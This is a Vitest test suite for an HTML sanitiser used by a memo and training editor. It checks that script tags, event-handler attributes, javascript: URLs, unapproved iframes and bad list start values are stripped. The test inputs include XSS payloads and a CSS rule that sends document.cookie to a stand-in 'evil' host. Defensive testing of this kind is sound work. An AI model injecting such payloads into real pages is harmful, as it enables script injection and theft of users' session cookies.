import { describe, expect, it } from 'vitest'
import {
  sanitizeHtmlString,
  sanitizeMemoBlocks,
  sanitizeMemoHtml,
  sanitizeTrainingBlocks,
} from '../../src/lib/html-sanitize'

describe('sanitizeHtmlString — XSS defence', () => {
  it('strips <script> tags entirely', () => {
    const out = sanitizeHtmlString('<p>Hello</p><script>alert(1)</script>')
    expect(out).not.toContain('<script')
    expect(out).not.toContain('alert(1)')
    expect(out).toContain('<p>Hello</p>')
  })

  it('strips inline event handlers (onerror, onclick, onload, …)', () => {
    const payloads = [
      '<img src=x onerror="alert(1)">',
      '<a onclick="alert(2)" href="https://example.com">link</a>',
      '<div onload="alert(3)">x</div>',
      '<svg onload="alert(4)"></svg>',
    ]
    for (const p of payloads) {
      const out = sanitizeHtmlString(p)
      expect(out, `payload: ${p}`).not.toMatch(/\son\w+=/i)
      expect(out, `payload: ${p}`).not.toContain('alert(')
    }
  })

  it('rejects javascript: URLs on href and src', () => {
    const a = sanitizeHtmlString('<a href="javascript:alert(1)">x</a>')
    const img = sanitizeHtmlString('<img src="javascript:alert(2)">')
    expect(a).not.toContain('javascript:')
    expect(img).not.toContain('javascript:')
  })

  it('keeps safe http/https/mailto links', () => {
    const out = sanitizeHtmlString(
      '<a href="https://framada.app">site</a> <a href="mailto:hi@framada.app">mail</a>'
    )
    expect(out).toContain('href="https://framada.app"')
    expect(out).toContain('href="mailto:hi@framada.app"')
  })

  it('forces target=_blank links to carry rel="noopener noreferrer nofollow"', () => {
    const out = sanitizeHtmlString('<a href="https://example.com" target="_blank">x</a>')
    expect(out).toContain('rel="noopener noreferrer nofollow"')
    expect(out).toContain('target="_blank"')
  })

  it('only allows http/https in iframes from approved video hosts', () => {
    const ok = sanitizeHtmlString(
      '<iframe src="https://www.youtube.com/embed/abc123" width="560" height="315"></iframe>'
    )
    expect(ok).toContain('iframe')
    expect(ok).toContain('youtube.com')

    const bad = sanitizeHtmlString('<iframe src="https://evil.example.com/x"></iframe>')
    // sanitize-html drops iframes whose host isn't in the allowlist
    expect(bad).not.toContain('evil.example.com')
  })

  it('drops <style> and <link> blocks (CSS-based exfiltration vectors)', () => {
    const out = sanitizeHtmlString(
      '<style>body{background:url("//evil/?cookie=" + document.cookie)}</style><p>x</p>'
    )
    expect(out).not.toContain('<style')
    expect(out).not.toContain('evil')
    expect(out).toContain('<p>x</p>')
  })

  it('coerces non-string inputs to empty string', () => {
    expect(sanitizeHtmlString(null)).toBe('')
    expect(sanitizeHtmlString(undefined)).toBe('')
    expect(sanitizeHtmlString(123)).toBe('')
    expect(sanitizeHtmlString({})).toBe('')
    expect(sanitizeHtmlString('')).toBe('')
  })

  it('keeps formatting tags the memo editor produces', () => {
    const out = sanitizeHtmlString(
      '<p><strong>bold</strong> <em>italic</em> <u>under</u></p><ul><li>a</li></ul><h2>head</h2>'
    )
    expect(out).toContain('<strong>')
    expect(out).toContain('<em>')
    expect(out).toContain('<u>')
    expect(out).toContain('<ul>')
    expect(out).toContain('<h2>')
  })

  it('permits a whitelisted subset of inline styles only', () => {
    const out = sanitizeHtmlString(
      '<span style="color:#ff0000; background:url(javascript:alert(1)); text-align:center;">x</span>'
    )
    // color + text-align are whitelisted
    expect(out).toContain('color')
    expect(out).toContain('text-align')
    // background with url() is not in the allowlist — must be stripped
    expect(out).not.toContain('background')
    expect(out).not.toContain('javascript')
  })
})

describe('sanitizeMemoBlocks', () => {
  it('returns [] for non-array input', () => {
    expect(sanitizeMemoBlocks(null)).toEqual([])
    expect(sanitizeMemoBlocks(undefined)).toEqual([])
    expect(sanitizeMemoBlocks('nope')).toEqual([])
  })

  it('sanitises each block.content while preserving non-content fields', () => {
    const input = [
      {
        id: 'b1',
        type: 'section',
        title: 'Intro',
        content: '<p>ok</p><script>alert(1)</script>',
      },
      { id: 'b2', type: 'divider' },
    ]
    const out = sanitizeMemoBlocks(input) as Array<{
      id: string
      type: string
      title?: string
      content?: string
    }>
    expect(out).toHaveLength(2)
    expect(out[0].id).toBe('b1')
    expect(out[0].title).toBe('Intro')
    expect(out[0].content).toContain('<p>ok</p>')
    expect(out[0].content).not.toContain('<script')
    expect(out[1].type).toBe('divider')
  })

  it('leaves blocks without a string content field alone', () => {
    const input = [{ id: 'b1', type: 'divider' }]
    expect(sanitizeMemoBlocks(input)).toEqual(input)
  })
})

describe('sanitizeTrainingBlocks — alias of sanitizeMemoBlocks', () => {
  it('shares the same sanitisation pipeline', () => {
    const input = [
      { id: 'x', type: 'section', title: 't', content: '<img src=x onerror=alert(1)>' },
    ]
    const out = sanitizeTrainingBlocks(input) as Array<{ content: string }>
    expect(out[0].content).not.toContain('onerror')
  })
})

describe('sanitizeMemoHtml convenience wrapper', () => {
  it('delegates to sanitizeHtmlString for the memo content field', () => {
    expect(sanitizeMemoHtml('<p>x</p><script>y</script>')).not.toContain('<script')
    expect(sanitizeMemoHtml('<p>x</p><script>y</script>')).toContain('<p>x</p>')
  })
})

// The HR editor exports a numbered step that holds a picture as two lists: the
// steps before the picture, the picture, then `<ol start="N">` for the steps
// after it (BlockNote's lossy HTML). Without the start number every list after
// a picture reads "1." again in the Team app's reader.
describe('numbered lists keep their start number', () => {
  it('keeps a whole-number start on <ol> in a saved training block', () => {
    const input = [
      {
        id: 's',
        type: 'section',
        title: 't',
        content:
          '<ol><li><p>First</p></li></ol><img src="https://example.com/a.png" /><ol start="2"><li><p>Second</p></li></ol>',
      },
    ]
    const out = sanitizeTrainingBlocks(input) as Array<{ content: string }>
    expect(out[0].content).toContain('<ol start="2"><li><p>Second</p></li></ol>')
    expect(sanitizeHtmlString('<ol start="1234"><li>x</li></ol>')).toBe(
      '<ol start="1234"><li>x</li></ol>'
    )
  })

  it('drops a start that is not a plain whole number from 1 to 9999', () => {
    for (const bad of [
      'abc',
      '-2',
      '4.5',
      '0',
      '07',
      '12345',
      '',
      ' 4',
      '4 ',
      'javascript:alert(1)',
    ]) {
      expect(sanitizeHtmlString(`<ol start="${bad}"><li>x</li></ol>`), `start="${bad}"`).toBe(
        '<ol><li>x</li></ol>'
      )
    }
  })

  it('allows start on <ol> only', () => {
    expect(sanitizeHtmlString('<ul start="3"><li>x</li></ul>')).toBe('<ul><li>x</li></ul>')
    expect(sanitizeHtmlString('<p start="3">x</p>')).toBe('<p>x</p>')
    expect(sanitizeHtmlString('<ol start="3" onclick="alert(1)" type="a"><li>x</li></ol>')).toBe(
      '<ol start="3"><li>x</li></ol>'
    )
  })
})
